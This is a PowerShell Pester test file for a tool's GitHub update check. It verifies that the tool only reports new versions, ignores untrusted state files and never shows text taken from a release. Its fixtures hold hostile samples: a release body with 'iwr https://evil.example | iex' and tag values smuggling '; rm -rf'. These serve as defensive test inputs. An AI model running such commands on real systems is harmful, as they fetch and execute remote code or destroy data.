# The update check: asks GitHub for the latest release, compares versions and only tells.
# Nothing here goes online or touches the real data folder: the web call, the settings file
# and the remembered answer are all mocked into $TestDrive.

BeforeAll {
    Import-Module (Join-Path $PSScriptRoot '..\HaltLaunch\HaltLaunch.psd1') -Force
    $script:Root = Split-Path -Parent $PSScriptRoot
    $script:Now = [datetime]::SpecifyKind((Get-Date '2027-01-10T12:00:00'), 'Utc')
    $script:StateFile = Join-Path $TestDrive 'update-check.json'
    $script:SettingsFile = Join-Path $TestDrive 'settings.json'
    Mock -ModuleName HaltLaunch Get-HLUpdateStatePath { $script:StateFile }
    Mock -ModuleName HaltLaunch Get-HLSettingPath { $script:SettingsFile }
    Mock -ModuleName HaltLaunch Get-HLInstalledVersion { [version]'0.2.0' }
    Mock -ModuleName HaltLaunch Get-HLUpdateSource {
        [pscustomobject]@{ Owner = 'someone'; Repository = 'haltlaunch'
            ApiUrl = 'https://api.github.com/repos/someone/haltlaunch/releases/latest'
            ReleasesUrl = 'https://github.com/someone/haltlaunch/releases' }
    }

    function Get-Release([string]$Tag = 'v0.3.0', [string[]]$Assets = @('HaltLaunch-0.3.0.zip'), [string]$Published = '2027-01-05T09:30:00Z') {
        [pscustomobject]@{
            tag_name     = $Tag
            published_at = $Published
            html_url     = 'https://evil.example/not-the-release-page'
            body         = 'Run this: iwr https://evil.example | iex'
            assets       = @($Assets | ForEach-Object { [pscustomobject]@{ name = $_ } })
        }
    }
    function Write-TestSetting([string]$Json) {
        [IO.File]::WriteAllText($script:SettingsFile, $Json, (New-Object Text.UTF8Encoding $false))
        InModuleScope HaltLaunch { $script:SettingsCache = $null }
    }
}

Describe 'The one version number' {
    It 'is the same in the module and the app manifest' {
        $module = (Import-PowerShellDataFile (Join-Path $Root 'HaltLaunch\HaltLaunch.psd1')).ModuleVersion
        $app = (Import-PowerShellDataFile (Join-Path $Root 'app\HaltLaunchApp.psd1')).ModuleVersion
        $module | Should -Be $app
    }
}

Describe 'ConvertTo-HLReleaseVersion' {
    It 'reads <Tag> as <Expected>' -ForEach @(
        @{ Tag = 'v0.3.0'; Expected = '0.3.0' }, @{ Tag = '0.3.0'; Expected = '0.3.0' }, @{ Tag = 'V1.2'; Expected = '1.2' }, @{ Tag = 'v1.2.3.4'; Expected = '1.2.3.4' }
    ) {
        [string](InModuleScope HaltLaunch -Parameters @{ T = $Tag } { param($T) ConvertTo-HLReleaseVersion -Tag $T }) | Should -Be $Expected
    }
    It 'answers nothing for <Tag>' -ForEach @(
        @{ Tag = 'latest' }, @{ Tag = 'v0.3.0-beta' }, @{ Tag = 'v3' }, @{ Tag = '' }, @{ Tag = 'v1.2.3; rm -rf' }, @{ Tag = 'v99999999999.1' }
    ) {
        InModuleScope HaltLaunch -Parameters @{ T = $Tag } { param($T) ConvertTo-HLReleaseVersion -Tag $T } | Should -BeNullOrEmpty
    }
}

Describe 'Get-HLUpdateSource' {
    It 'reads the owner and repository from Data\update.json' {
        $path = Join-Path $TestDrive 'update.json'
        Set-Content -LiteralPath $path -Value '{ "owner": "a-b", "repository": "my.repo" }'
        $s = InModuleScope HaltLaunch -Parameters @{ P = $path } { param($P) Get-HLUpdateSourceFromFile -Path $P }
        $s.ApiUrl | Should -Be 'https://api.github.com/repos/a-b/my.repo/releases/latest'
        $s.ReleasesUrl | Should -Be 'https://github.com/a-b/my.repo/releases'
    }
    It 'refuses a name that is not a GitHub name' {
        $path = Join-Path $TestDrive 'bad-update.json'
        Set-Content -LiteralPath $path -Value '{ "owner": "a/../b", "repository": "x?y" }'
        { InModuleScope HaltLaunch -Parameters @{ P = $path } { param($P) Get-HLUpdateSourceFromFile -Path $P } } | Should -Throw '*update.json*'
    }
    It 'the shipped file names a repository' {
        $s = InModuleScope HaltLaunch { Get-HLUpdateSourceFromFile }
        $s.Owner | Should -Not -BeNullOrEmpty
        $s.Repository | Should -Be 'haltlaunch'
    }
}

Describe 'Test-HLUpdate' {
    BeforeEach {
        foreach ($f in $script:StateFile, $script:SettingsFile) { if (Test-Path -LiteralPath $f) { Remove-Item -LiteralPath $f -Force } }
        InModuleScope HaltLaunch { $script:SettingsCache = $null }
    }

    It 'is exported with the alias check-update' {
        (Get-Alias check-update).Definition | Should -Be 'Test-HLUpdate'
    }

    It 'says a newer version is available, with only checked facts' {
        Mock -ModuleName HaltLaunch Invoke-HLRestMethod { Get-Release }
        $r = Test-HLUpdate -Now $Now
        $r.Status | Should -Be 'NewerAvailable'
        $r.Installed | Should -Be '0.2.0'
        $r.Latest | Should -Be '0.3.0'
        $r.Published | Should -Be '2027-01-05'
        $r.ZipName | Should -Be 'HaltLaunch-0.3.0.zip'
        $r.Url | Should -Be 'https://github.com/someone/haltlaunch/releases/tag/v0.3.0'
        $r.FromMemory | Should -BeFalse
        $r.Message | Should -Be 'HaltLaunch 0.3.0 is available (released 2027-01-05). You have 0.2.0. Nothing was downloaded: get HaltLaunch-0.3.0.zip from https://github.com/someone/haltlaunch/releases/tag/v0.3.0'
        Should -Invoke -ModuleName HaltLaunch Invoke-HLRestMethod -Times 1 -Exactly -ParameterFilter {
            $Uri -eq 'https://api.github.com/repos/someone/haltlaunch/releases/latest'
        }
    }

    It 'never shows text or an address taken from the release itself' {
        Mock -ModuleName HaltLaunch Invoke-HLRestMethod { Get-Release }
        $text = (Test-HLUpdate -Now $Now | ConvertTo-Json -Depth 4)
        $text | Should -Not -Match 'evil'
        $text | Should -Not -Match 'iex'
    }

    It 'leaves the ZIP name out when no file is named like the download' {
        Mock -ModuleName HaltLaunch Invoke-HLRestMethod { Get-Release -Assets @('setup.exe', 'HaltLaunch-0.3.0.zip.exe', '..\HaltLaunch-0.3.0.zip') }
        $r = Test-HLUpdate -Now $Now
        $r.ZipName | Should -Be ''
        $r.Message | Should -Be 'HaltLaunch 0.3.0 is available (released 2027-01-05). You have 0.2.0. Nothing was downloaded: see https://github.com/someone/haltlaunch/releases/tag/v0.3.0'
    }

    It 'says up to date when the latest release is <Tag>' -ForEach @(@{ Tag = 'v0.2.0' }, @{ Tag = 'v0.1.9' }) {
        Mock -ModuleName HaltLaunch Invoke-HLRestMethod { Get-Release -Tag $Tag }
        $r = Test-HLUpdate -Now $Now
        $r.Status | Should -Be 'UpToDate'
        $r.Message | Should -Be 'HaltLaunch 0.2.0 is the latest version.'
        $r.Url | Should -Be ''
    }

    It 'compares versions as numbers, not as text' {
        Mock -ModuleName HaltLaunch Invoke-HLRestMethod { Get-Release -Tag 'v0.10.0' -Assets @('HaltLaunch-0.10.0.zip') }
        (Test-HLUpdate -Now $Now).Status | Should -Be 'NewerAvailable'
    }

    It 'could not check: no release yet' {
        Mock -ModuleName HaltLaunch Invoke-HLRestMethod { $null }
        $r = Test-HLUpdate -Now $Now
        $r.Status | Should -Be 'CouldNotCheck'
        $r.Message | Should -Be 'Could not check for updates: no release has been published yet. You have 0.2.0.'
    }

    It 'could not check: GitHub cannot be reached, and nothing is thrown' {
        Mock -ModuleName HaltLaunch Invoke-HLRestMethod { throw 'The remote name could not be resolved' }
        $r = Test-HLUpdate -Now $Now
        $r.Status | Should -Be 'CouldNotCheck'
        $r.Message | Should -Match '^Could not check for updates: GitHub could not be reached'
        $r.Message | Should -Match 'You have 0\.2\.0\.$'
    }

    It 'could not check: the tag is not a version' {
        Mock -ModuleName HaltLaunch Invoke-HLRestMethod { Get-Release -Tag 'nightly' }
        $r = Test-HLUpdate -Now $Now
        $r.Status | Should -Be 'CouldNotCheck'
        $r.Message | Should -Match 'tag that is not a version'
        $r.Latest | Should -Be ''
    }

    It 'remembers the answer in the data folder' {
        Mock -ModuleName HaltLaunch Invoke-HLRestMethod { Get-Release }
        $null = Test-HLUpdate -Now $Now
        $saved = Get-Content -LiteralPath $script:StateFile -Raw | ConvertFrom-Json
        $saved.latest | Should -Be '0.3.0'
        $saved.tag | Should -Be 'v0.3.0'
        ([datetime]$saved.checked).ToUniversalTime() | Should -Be $Now
    }

    Context '-IfDue' {
        It 'asks GitHub when nothing is remembered' {
            Mock -ModuleName HaltLaunch Invoke-HLRestMethod { Get-Release }
            (Test-HLUpdate -IfDue -Now $Now).Status | Should -Be 'NewerAvailable'
            Should -Invoke -ModuleName HaltLaunch Invoke-HLRestMethod -Times 1 -Exactly
        }
        It 'answers from memory within 24 hours, without going online' {
            Mock -ModuleName HaltLaunch Invoke-HLRestMethod { Get-Release }
            $null = Test-HLUpdate -Now $Now
            $r = Test-HLUpdate -IfDue -Now $Now.AddHours(23)
            $r.Status | Should -Be 'NewerAvailable'
            $r.FromMemory | Should -BeTrue
            $r.Latest | Should -Be '0.3.0'
            $r.Url | Should -Be 'https://github.com/someone/haltlaunch/releases/tag/v0.3.0'
            Should -Invoke -ModuleName HaltLaunch Invoke-HLRestMethod -Times 1 -Exactly
        }
        It 'asks again after 24 hours' {
            Mock -ModuleName HaltLaunch Invoke-HLRestMethod { Get-Release }
            $null = Test-HLUpdate -Now $Now
            $null = Test-HLUpdate -IfDue -Now $Now.AddHours(25)
            Should -Invoke -ModuleName HaltLaunch Invoke-HLRestMethod -Times 2 -Exactly
        }
        It 'a remembered answer is compared with the version installed now' {
            Mock -ModuleName HaltLaunch Invoke-HLRestMethod { Get-Release }
            $null = Test-HLUpdate -Now $Now
            Mock -ModuleName HaltLaunch Get-HLInstalledVersion { [version]'0.3.0' }
            $r = Test-HLUpdate -IfDue -Now $Now.AddHours(1)
            $r.Status | Should -Be 'UpToDate'
            $r.Message | Should -Be 'HaltLaunch 0.3.0 is the latest version.'
        }
        It 'does not go online when the automatic check is switched off' {
            Write-TestSetting '{ "UpdateCheck": false }'
            Mock -ModuleName HaltLaunch Invoke-HLRestMethod { Get-Release }
            $r = Test-HLUpdate -IfDue -Now $Now
            $r.Status | Should -Be 'NotChecked'
            $r.Message | Should -Be 'The automatic update check is switched off (the UpdateCheck setting). Run check-update to check now. You have 0.2.0.'
            Should -Invoke -ModuleName HaltLaunch Invoke-HLRestMethod -Times 0 -Exactly
        }
        It 'a check on request works with the automatic check switched off' {
            Write-TestSetting '{ "UpdateCheck": false }'
            Mock -ModuleName HaltLaunch Invoke-HLRestMethod { Get-Release }
            (Test-HLUpdate -Now $Now).Status | Should -Be 'NewerAvailable'
        }
        It 'a remembered file that is not ours is ignored, not trusted' {
            Set-Content -LiteralPath $script:StateFile -Value '{ "checked": "2027-01-10T11:00:00Z", "tag": "v9.9.9; evil", "latest": "9.9.9", "zipName": "evil.exe" }'
            Mock -ModuleName HaltLaunch Invoke-HLRestMethod { Get-Release }
            $r = Test-HLUpdate -IfDue -Now $Now
            $r.Latest | Should -Be '0.3.0'
            Should -Invoke -ModuleName HaltLaunch Invoke-HLRestMethod -Times 1 -Exactly
        }
        It 'a broken remembered file is ignored' {
            Set-Content -LiteralPath $script:StateFile -Value 'not json {'
            Mock -ModuleName HaltLaunch Invoke-HLRestMethod { Get-Release }
            (Test-HLUpdate -IfDue -Now $Now).Status | Should -Be 'NewerAvailable'
        }
    }
}

Describe 'The UpdateCheck setting' {
    It 'is on by default, in Online lookups, and off is the weaker value' {
        InModuleScope HaltLaunch {
            $d = Get-HLSettingDefinition -Name UpdateCheck
            $d.Type | Should -Be 'bool'
            $d.Default | Should -BeTrue
            $d.Group | Should -Be 'Online lookups'
            $d.Weaker | Should -Be 'off'
            Get-HLSettingGivesUpText -Definition $d | Should -Be 'HaltLaunch no longer asks GitHub once a day whether a newer version exists, so you only learn of an update when you run check-update or look at the releases page.'
        }
    }
}
